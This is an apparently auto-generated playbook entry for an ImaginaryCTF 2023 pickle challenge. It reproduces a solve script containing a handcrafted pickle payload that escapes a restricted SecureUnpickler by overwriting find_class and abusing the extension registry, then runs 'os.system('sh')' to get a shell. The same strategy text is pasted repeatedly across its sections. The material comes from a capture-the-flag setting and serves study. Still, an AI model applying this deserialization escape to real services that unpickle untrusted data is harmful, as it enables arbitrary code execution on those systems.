# challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0D258D781E6ED161`
> Repository: ImaginaryCTF/ImaginaryCTF-2023-Challenges
> Original path: Misc/you_shall_not_call/challenge/solve.py
> Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Misc/you_shall_not_call/challenge/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** ImaginaryCTF 2023 Challenges
**Difficulty:** 

## Description

Strategy: - GLOBAL __main__.pickle - GLOBAL __main__.__main__ - GLOBAL __main__.__builtins__ - BUILD  __main__.__dict__ |= __main__.__builtins__ - GLOBAL __main__.SecureUnpickler - GLOBAL __main__.getattr - BUILD  SecureUnpickler.find_class = getattr - BUILD  pickle._inverted_registry = { 1: (__main__, "exec"), 2: ("import os; os.system('sh')",) } - EXT1   1 - BUILD  SecureUnpickler.find_class = exec - EXT1   2

## Concept

Strategy: - GLOBAL __main__.pickle - GLOBAL __main__.__main__ - GLOBAL __main__.__builtins__ - BUILD  __main__.__dict__ |= __main__.__builtins__ - GLOBAL __main__.SecureUnpickler - GLOBAL __main__.getattr - BUILD  SecureUnpickler.find_class = getattr - BUILD  pickle._inverted_registry = { 1: (__main__, "exec"), 2: ("import os; os.system('sh')",) } - EXT1   1 - BUILD  SecureUnpickler.find_class = exec - EXT1   2

## Objective

Use the documented challenge script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- challenge
- miscellaneous

## Phases

### analysis: Review the documented script

Strategy: - GLOBAL __main__.pickle - GLOBAL __main__.__main__ - GLOBAL __main__.__builtins__ - BUILD  __main__.__dict__ |= __main__.__builtins__ - GLOBAL __main__.SecureUnpickler - GLOBAL __main__.getattr - BUILD  SecureUnpickler.find_class = getattr - BUILD  pickle._inverted_registry = { 1: (__main__, "exec"), 2: ("import os; os.system('sh')",) } - EXT1   1 - BUILD  SecureUnpickler.find_class = exec - EXT1   2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
from pickletools import dis
data = b'''\x80\4c__main__\npickle\n\x940c__main__\n__main__\n\x94c__main__\n__builtins__\nb0c__main__\nSecureUnpickler\nN}Vfind_class\nc__main__\ngetattr\ns\x86bh\0}V_inverted_registry\n}K\1h\1Vexec\n\x86sK\2Vimport os; os.system('sh')\n\x85ssb0\x82\1\x940N}Vfind_class\nh\2s\x86b0\x82\2.'''
dis(data)

print('-'*50)
print(data.hex())

# Strategy:
#  - GLOBAL __main__.pickle
#  - GLOBAL __main__.__main__
#  - GLOBAL __main__.__builtins__
#  - BUILD  __main__.__dict__ |= __main__.__builtins__
#  - GLOBAL __main__.SecureUnpickler
#  - GLOBAL __main__.getattr
#  - BUILD  SecureUnpickler.find_class = getattr
#  - BUILD  pickle._inverted_registry = { 1: (__main__, "exec"), 2: ("import os; os.system('sh')",) }
#  - EXT1   1
#  - BUILD  SecureUnpickler.find_class = exec
#  - EXT1   2
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ImaginaryCTF/ImaginaryCTF-2023-Challenges`
- Path: `Misc/you_shall_not_call/challenge/solve.py`
- Commit: `4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e`
- URL: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Misc/you_shall_not_call/challenge/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
